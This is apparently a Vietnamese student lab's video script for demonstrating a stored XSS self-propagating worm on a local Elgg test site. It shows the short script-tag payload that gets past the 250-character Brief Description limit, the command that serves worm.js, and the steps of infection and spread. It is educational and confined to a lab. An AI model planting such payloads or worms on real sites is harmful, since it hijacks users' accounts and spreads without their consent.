# Kịch bản quay video demo — Stored XSS + Self-Propagation Worm

> **Phạm vi:** chỉ quay trong lab cục bộ `elgg-lab.test:8081` do nhóm tự dựng.
> Không mở LAN/Internet, không dùng dữ liệu thật, không quay `.env`, mật khẩu, cookie hoặc token.
>
> **Thời lượng mục tiêu:** 10–12 phút. Bản ngắn 5–6 phút: bỏ Phần 5 (DB) và rút gọn Phần 1.
>
> Kịch bản bám đúng 4 yêu cầu của đề:
> 1. Cách khai thác lỗi trên **Brief Description bị giới hạn 250 ký tự**.
> 2. Cách tạo **web server** chứa file `.js`.
> 3. **Nội dung file `worm.js`**.
> 4. **Quá trình thực hiện tấn công** (kết bạn + sửa Brief + đổi About me + tự lan).

### Đối chiếu nhanh 4 yêu cầu video

| Yêu cầu của đề | Cảnh |
| --- | --- |
| 1. Khai thác Brief Description bị giới hạn 250 ký tự | Cảnh 1 |
| 2. Tạo web server chứa file `.js` | Cảnh 2 |
| 3. Nội dung file `worm.js` | Cảnh 2 |
| 4. Quá trình thực hiện tấn công | Cảnh 3–4 (xác minh ở Cảnh 5) |

### Đối chiếu 3 hành vi worm

| Hành vi | Cảnh |
| --- | --- |
| (a) Tự kết bạn với tài khoản tấn công | Cảnh 3, 4 |
| (b) Chép payload vào Brief Description nạn nhân | Cảnh 3, 4; xác minh Cảnh 5 |
| (c) Đổi About me thành “Tài khoản này đã bị Hack bởi 23001913” | Cảnh 3, 4; xác minh Cảnh 5 |

---

## 0. Trước khi bấm Record

### 0.1. Checklist hạ tầng

```powershell
cd D:\Workplace\XSS-WORM-ATMT

# 1) Stack đang chạy, DB healthy
docker compose ps

# 2) Elgg trả 200
curl.exe -s -o NUL -w "elgg=%{http_code}`n" http://elgg-lab.test:8081/

# 3) Worm server trả 200 (nếu chưa chạy, xem 0.3)
curl.exe -s -o NUL -w "worm=%{http_code}`n" http://127.0.0.1:8000/worm.js
```

Kết quả đúng: `xss-lab-db ... (healthy)`, `elgg=200`, `worm=200`.

### 0.2. Chuẩn bị màn hình

- Dùng **Chrome profile sạch** (không tab cá nhân, không bookmark lạ), zoom 110–125%.
- Tắt thông báo Windows/Chrome; đóng các cửa sổ chứa `.env`, GitHub, chat.
- Chuẩn bị 3 cửa sổ:
  1. **Chrome** — demo.
  2. **Terminal A** — web server chứa `worm.js`.
  3. **Terminal B** — các lệnh `seed/verify/reset`.
- Mở sẵn `experiments/worm_live/worm_payload/worm.js` trong VS Code/Notepad (để trình bày nội dung).
- Quay bằng OBS (1080p, 30 fps, mic rõ) hoặc Xbox Game Bar. Nhớ bật hiển thị con trỏ chuột.

### 0.3. Đưa lab về trạng thái demo

Terminal A — web server (giữ nguyên suốt video):

```powershell
cd D:\Workplace\XSS-WORM-ATMT\experiments\worm_live\worm_payload
python -m http.server 8000 --bind 127.0.0.1
```

Terminal B — reset rồi seed:

```powershell
cd D:\Workplace\XSS-WORM-ATMT
$env:LAB_PASSWORD = "<mật khẩu lab của nhóm>"
python experiments\worm_live\tools\reset.py
python experiments\worm_live\tools\seed.py
python experiments\worm_live\tools\verify.py
```

Trạng thái mong muốn trước khi quay:

```text
student_one   Brief = payload   About me = KHÔNG   (attacker, GUID 56)
student_two   sạch
reviewer      sạch
observer      sạch
```

> Nếu `worm=200` đã đúng vì server đang chạy sẵn, **không mở thêm** một server nữa (sẽ trùng cổng 8000).

---

## 1. Tài khoản và URL dùng trong video

| Tài khoản | GUID | Vai trò | Mật khẩu |
| --- | --- | --- | --- |
| `student_one` | 56 | Tài khoản tấn công / nguồn phát tán | mật khẩu lab |
| `student_two` | 57 | Nạn nhân 1 | mật khẩu lab |
| `reviewer` | 58 | Nạn nhân 2 (chứng minh tự lan) | mật khẩu lab |
| `observer` | 59 | Nạn nhân dự phòng | mật khẩu lab |
| `lab_admin` | 49 | Quản trị (không dùng trong demo) | mật khẩu admin |

| Mục | URL |
| --- | --- |
| Elgg | `http://elgg-lab.test:8081/` |
| Hồ sơ attacker | `http://elgg-lab.test:8081/profile/student_one` |
| Hồ sơ nạn nhân 1 | `http://elgg-lab.test:8081/profile/student_two` |
| Bạn bè nạn nhân | `http://elgg-lab.test:8081/friends/student_two` |
| Worm server | `http://127.0.0.1:8000/worm.js` |

**MSV dùng trong demo:** `23001913` (hằng `MSV` trong `worm.js`).
**Payload:** `<script src="http://127.0.0.1:8000/worm.js"></script>` — **53 ký tự**.

---

## 2. Timeline tổng

| Thời gian | Phần | Nội dung | Bằng chứng cần thấy |
| --- | --- | --- | --- |
| 0:00–0:40 | Mở đầu | Giới thiệu nhóm, đề tài, phạm vi lab, agenda 4 phần | Slide/trang giới thiệu |
| 0:40–3:00 | **Phần 1** | Brief Description + giới hạn 250 + payload 53 ký tự | Ô nhập `maxlength=250`, chuỗi dài bị cắt, payload 53 |
| 3:00–4:30 | **Phần 2** | Tạo web server + nội dung `worm.js` | Terminal `http.server`, trình duyệt mở `worm.js`, source |
| 4:30–7:00 | **Phần 3** | Tấn công nạn nhân 1 (`student_two` xem `student_one`) | Network `worm.js` 200, About me/Friends/Brief thay đổi |
| 7:00–9:00 | **Phần 4** | Tự lan sang nạn nhân 2 (`reviewer` xem `student_two`) | `worm.js` 200 lần nữa, reviewer bị lây |
| 9:00–10:00 | **Phần 5** | Xác minh DB | Bảng `verify.py --db`, annotation + quan hệ friend |
| 10:00–11:00 | **Phần 6** | Reset + kết luận, giới hạn, đạo đức | `reset.py` đưa hồ sơ về sạch |

---

## 3. Kịch bản chi tiết từng cảnh

### Cảnh 0 — Mở đầu (0:00–0:40)

**Màn hình:** slide hoặc trang README module.

**Lời thoại gợi ý:**
> “Nhóm em làm đề tài Stored XSS và XSS worm. Lab chạy hoàn toàn cục bộ bằng Docker:
> Elgg 3.3.3 ở `elgg-lab.test:8081`, MySQL bên trong Docker network, và một web server
> riêng ở `127.0.0.1:8000` để chứa file `worm.js`. Video gồm bốn phần: giới hạn 250 ký tự
> của Brief Description, tạo web server, nội dung worm, và quá trình tấn công thực tế.
> Đây là dữ liệu giả lập, không tấn công hệ thống thật.”

**Thao tác:** không cần click; hiện sơ đồ luồng:

```text
Nạn nhân mở profile  →  HTML chứa <script src="http://127.0.0.1:8000/worm.js">
        →  trình duyệt tải worm.js  →  worm chạy dưới phiên nạn nhân
        →  (a) kết bạn  (b) chép payload vào Brief  (c) đổi About me
        →  hồ sơ nạn nhân thành điểm phát tán mới
```

---

### Cảnh 1 — Brief Description và giới hạn 250 ký tự (0:40–3:00)

**Mục tiêu:** chứng minh Brief Description bị giới hạn 250 ký tự, nên không thể chứa
toàn bộ worm self-contained; chỉ có thể chèn một thẻ `<script src=...>` ngắn.

**Thao tác:**

1. Đăng nhập `student_one` (mật khẩu lab).
2. Vào hồ sơ → **Edit profile** (`/profile/student_one/edit`).
3. Click vào ô **Brief description** — giá trị đang lưu là payload 53 ký tự do `seed.py` cài trước đó.
4. Mở **F12 → Console**, gõ:

   ```js
   document.querySelector('[name=briefdescription]').maxLength
   ```

   → hiện `250`. (Hoặc F12 → Elements, chỉ vào thuộc tính `maxlength="250"`.)

5. Thử dán một chuỗi dài hơn 250 ký tự vào ô (ví dụ giữ phím `a` hoặc dán một đoạn văn).
   → ô chỉ nhận tối đa 250 ký tự. **Ctrl+A, Delete** để xóa, không bấm Save.
6. Mở Console, kiểm tra độ dài payload:

   ```js
   '<script src="http://127.0.0.1:8000/worm.js"></script>'.length
   ```

   → `53`.

7. Giải thích: một worm self-contained (toàn bộ logic) dài hàng nghìn ký tự, không lọt
   qua 250; vì vậy dùng **Link approach**: chỉ lưu 53 ký tự trỏ tới file `.js` bên ngoài.

**Lời thoại gợi ý:**
> “Brief description bị giới hạn 250 ký tự. Một worm self-contained cần cả logic kết bạn,
> sửa profile và sao chép payload — dài hơn 250 rất nhiều. Nên nhóm em chỉ chèn một thẻ
> script 53 ký tự, trỏ tới file worm.js đặt trên web server bên ngoài. Đây là cách bypass
> giới hạn độ dài.”

**Bằng chứng cần quay:** ô nhập + `maxLength = 250` + chuỗi bị cắt + payload 53.

> Không bấm Save với chuỗi dài; nếu lỡ lưu, chạy lại `reset.py` + `seed.py` trước cảnh sau.

---

### Cảnh 2 — Web server và nội dung `worm.js` (3:00–4:30)

**Mục tiêu:** trình bày cách dựng web server bên ngoài và nội dung file worm.

**Thao tác:**

1. Chuyển sang **Terminal A**. Chạy `Get-ChildItem` → chỉ thấy `worm.js`. Sau đó chỉ vào lệnh:

   ```powershell
   cd D:\Workplace\XSS-WORM-ATMT\experiments\worm_live\worm_payload
   python -m http.server 8000 --bind 127.0.0.1
   ```

   Giải thích: `--bind 127.0.0.1` chỉ máy này truy cập được; thư mục chỉ chứa `worm.js`.

2. Mở Chrome tab mới: `http://127.0.0.1:8000/worm.js` → thấy mã JavaScript.
3. Chuyển sang VS Code/Notepad đang mở `worm.js`, chỉ 3 khối:
   - `(a)` `action/friends/add` — tự kết bạn với attacker GUID 56.
   - `(b)` `briefdescription = PAYLOAD` — chép payload sang nạn nhân.
   - `(c)` `description = HACK_MSG` — đổi About me thành “Tài khoản này đã bị Hack bởi 23001913”.
4. Chỉ thêm 2 cơ chế an toàn/ổn định:
   - Guard `LAB_HOST === 'elgg-lab.test'`: ngoài lab, worm dừng ngay.
   - Poll `elgg` tối đa 10 giây + `window.__wormRan`: chờ Elgg nạp xong, tránh 2 POST đua nhau.

**Lời thoại gợi ý:**
> “Đây là web server bên ngoài origin Elgg, chỉ phục vụ đúng file worm.js trên loopback.
> Khi nạn nhân mở hồ sơ chứa thẻ script, trình duyệt nạn nhân tự tải file này và chạy
> trong phiên đăng nhập của họ. File worm làm ba việc: kết bạn với tài khoản tấn công,
> chép payload vào Brief Description của nạn nhân, và đổi About me. Guard hostname đảm bảo
> file này vô hại nếu bị đưa ra khỏi lab.”

**Bằng chứng cần quay:** terminal `http.server`, tab `worm.js`, source 3 khối (a)(b)(c).

---

### Cảnh 3 — Tấn công nạn nhân 1 (4:30–7:00)

**Mục tiêu:** chứng minh trình duyệt nạn nhân tự tải `worm.js` và 3 hành động xảy ra.

**Thao tác:**

1. Trên Chrome: đăng xuất `student_one`, đăng nhập `student_two`.
2. Mở **F12 → Network**, tick **Disable cache**, để trống bộ lọc.
3. Mở `http://elgg-lab.test:8081/profile/student_one`.
4. Trong Network, tìm dòng `worm.js` → **Status 200**. Click vào để chỉ URL
   `http://127.0.0.1:8000/worm.js` và initiator là thẻ script.
5. Chuyển sang tab **Console**, gõ:

   ```js
   window.__wormLab
   ```

   → sau 2–3 giây thấy `{status: "done:200"}` (POST profile/edit thành công).

6. Chờ 2–3 giây rồi **F5** (hoặc Ctrl+F5).
7. Kiểm tra hồ sơ `student_two` (bấm avatar/tên):
   - **About me** = “Tài khoản này đã bị Hack bởi 23001913”.
   - **More → Friends** (hoặc mở `/friends/student_two`) → có **Student One**.
   - Brief Description chứa payload: **Ctrl+U** (view source) → Ctrl+F `worm.js` → thấy
     `<script src="http://127.0.0.1:8000/worm.js"></script>`.
8. Giải thích: hồ sơ `student_two` giờ là điểm phát tán mới.

**Lời thoại gợi ý:**
> “Em đang đăng nhập student_two. Em mở hồ sơ student_one — hồ sơ này chứa payload trong
> Brief Description. Network cho thấy trình duyệt của student_two tự tải worm.js từ
> 127.0.0.1:8000 với status 200. Worm chạy dưới phiên của student_two: kết bạn với
> student_one, chép payload vào Brief Description của student_two, và đổi About me.
> Bây giờ hồ sơ student_two cũng là nguồn phát tán.”

**Bằng chứng cần quay:** Network `worm.js 200`, `window.__wormLab`, About me, Friends,
view-source có thẻ script.

---

### Cảnh 4 — Tự lan truyền (7:00–9:00)

**Mục tiêu:** chứng minh mắt xích thứ 2 — nạn nhân mới chỉ cần xem hồ sơ đã nhiễm.

**Thao tác:**

1. Đăng xuất `student_two`, đăng nhập `reviewer`.
2. **Không** mở hồ sơ `student_one`; mở hồ sơ **`student_two`**:
   `http://elgg-lab.test:8081/profile/student_two`.
3. Network: thấy `worm.js` **200** (lần tải mới, từ hồ sơ student_two).
4. Chờ 2–3 giây, F5.
5. Kiểm tra hồ sơ `reviewer`: About me bị đổi, Friends có **Student One**, Brief Description
   chứa payload.
6. Giải thích chuỗi: `student_one` → `student_two` → `reviewer`; không cần tương tác gì
   ngoài việc xem hồ sơ.

**Lời thoại gợi ý:**
> “Bây giờ em đăng nhập reviewer và chỉ mở hồ sơ student_two — không mở hồ sơ gốc.
> Worm.js lại được tải, và reviewer cũng bị đổi About me, kết bạn với student_one, và
> Brief Description chứa payload. Đây là self-propagation: mỗi hồ sơ bị lây trở thành
> điểm phát tán tiếp theo.”

**Bằng chứng cần quay:** Network `worm.js 200` khi mở profile student_two, hồ sơ reviewer
bị thay đổi.

---

### Cảnh 5 — Xác minh bằng dữ liệu thô (9:00–10:00)

**Mục tiêu:** chốt bằng chứng HTTP + MySQL, không chỉ giao diện.

**Thao tác:**

1. Terminal B:

   ```powershell
   python experiments\worm_live\tools\verify.py --db
   ```

2. Chỉ vào bảng:

   ```text
   student_one  CÓ      KHÔNG   -
   student_two  CÓ      CÓ      CÓ
   reviewer     CÓ      CÓ      CÓ
   observer     KHÔNG   KHÔNG   KHÔNG
   ```

3. Chỉ các dòng DB:
   - `profile:briefdescription` của 56/57/58 chứa `<script src="...worm.js">`.
   - `profile:description` của 57/58 = “Tài khoản này đã bị Hack bởi 23001913”.
   - Quan hệ `friend`: 57→56, 58→56.
4. Giải thích: Brief Description là **vector chèn**; About me chỉ là **đích bị ghi đè**.

**Lời thoại gợi ý:**
> “Bảng này kiểm tra qua HTTP; phần dưới là dữ liệu thô trong MySQL. Các annotation
> profile:briefdescription của student_two và reviewer chứa đúng payload; profile:description
> chứa thông báo hack; bảng quan hệ có friend từ 57 và 58 tới 56. Như vậy cả ba hành động
> đều được ghi nhận ở tầng dữ liệu.”

> Một số giá trị seed tiếng Việt có thể hiển thị mojibake trong MySQL client; chỉ cần chỉ
> các dòng payload/description/friend là đủ kết luận.

---

### Cảnh 6 — Reset và kết luận (10:00–11:00)

**Thao tác:**

1. Terminal B:

   ```powershell
   python experiments\worm_live\tools\reset.py
   python experiments\worm_live\tools\verify.py
   ```

   → cả bốn hồ sơ sạch, quan hệ bạn bè bị xóa.

2. Kết luận trên màn hình (slide/README):
   - Điều kiện gốc: dữ liệu người dùng được lưu và trình duyệt diễn giải thành mã.
   - Giới hạn 250 ký tự không ngăn được worm; chỉ làm payload phải ngắn và dùng file ngoài.
   - Phòng thủ: input sanitization, output encoding đúng ngữ cảnh, CSP chặt, HttpOnly chỉ
     giảm đọc cookie chứ không ngăn script chạy.
   - Giới hạn của demo: lab cục bộ, dữ liệu giả lập, chưa kiểm thử mọi plugin/AJAX.

**Lời thoại gợi ý:**
> “Sau demo, nhóm em reset lại hồ sơ và xóa quan hệ bạn bè, không xóa volume. Kết luận:
> lỗi nằm ở việc trình duyệt diễn giải dữ liệu lưu thành mã; giới hạn độ dài chỉ thay đổi
> cách đóng gói payload, không phải biện pháp phòng thủ. Cảm ơn thầy/cô và các bạn.”

---

## 4. Bảng lệnh nhanh

```powershell
# Terminal A — web server chứa worm
cd D:\Workplace\XSS-WORM-ATMT\experiments\worm_live\worm_payload
python -m http.server 8000 --bind 127.0.0.1

# Terminal B — chuẩn bị / kiểm tra / khôi phục
cd D:\Workplace\XSS-WORM-ATMT
$env:LAB_PASSWORD = "<mật khẩu lab>"

python experiments\worm_live\tools\reset.py
python experiments\worm_live\tools\seed.py
python experiments\worm_live\tools\verify.py
python experiments\worm_live\tools\verify.py --db
python experiments\worm_live\tools\reset.py
```

> Mỗi cửa sổ PowerShell mới cần set lại `$env:LAB_PASSWORD`.

---

## 5. Lỗi thường gặp khi quay

| Hiện tượng | Nguyên nhân / cách xử lý |
| --- | --- |
| `worm.js` 200 nhưng không có hiệu ứng | Chờ 2–3 s rồi F5; Console xem `window.__wormLab.status`; đảm bảo server 8000 còn chạy |
| Không thấy `worm.js` trong Network | Chưa `seed.py`; server 8000 tắt; đang mở sai hồ sơ (phải là hồ sơ nguồn) |
| About me có nhãn nhưng trống | Hai POST đua nhau tạo annotation trùng; chạy `reset.py` rồi `seed.py` và quay lại cảnh |
| Trang hiện dữ liệu cũ | Ctrl+F5; xóa cache Elgg: `docker exec xss-lab-web sh -c "rm -rf /var/elgg-data/caches/stash"` rồi `docker restart xss-lab-web` |
| Đăng nhập thất bại | `$env:LAB_PASSWORD` không khớp hash trong `.env`; hoặc volume DB cũ |
| Cổng 8000 bận | Tắt server cũ; không đổi cổng vì payload đang hardcode 8000 |
| Form không có `maxlength=250` | Image web chưa rebuild: `docker compose build web; docker compose up -d` |

---

## 6. Sau khi quay

- Chạy `reset.py` + `verify.py` để lab sạch.
- Dừng worm server (Ctrl+C) nếu không dùng nữa.
- Kiểm tra lại video: không lộ `.env`, mật khẩu, token, cookie, tab cá nhân.
- Đặt tên file video theo quy định lớp; nộp kèm README/module `worm_live`.

---

## 7. Phân công gợi ý (nếu quay nhóm)

| Vai trò | Việc |
| --- | --- |
| Người thuyết minh | Đọc lời thoại, dẫn từng phần |
| Người thao tác | Login, mở profile, F12, chạy lệnh |
| Người quay | OBS, kiểm tra mic/khung hình |
| Người hậu kỳ | Cắt đoạn chờ, che thông tin nhạy cảm, chèn tiêu đề 4 phần |
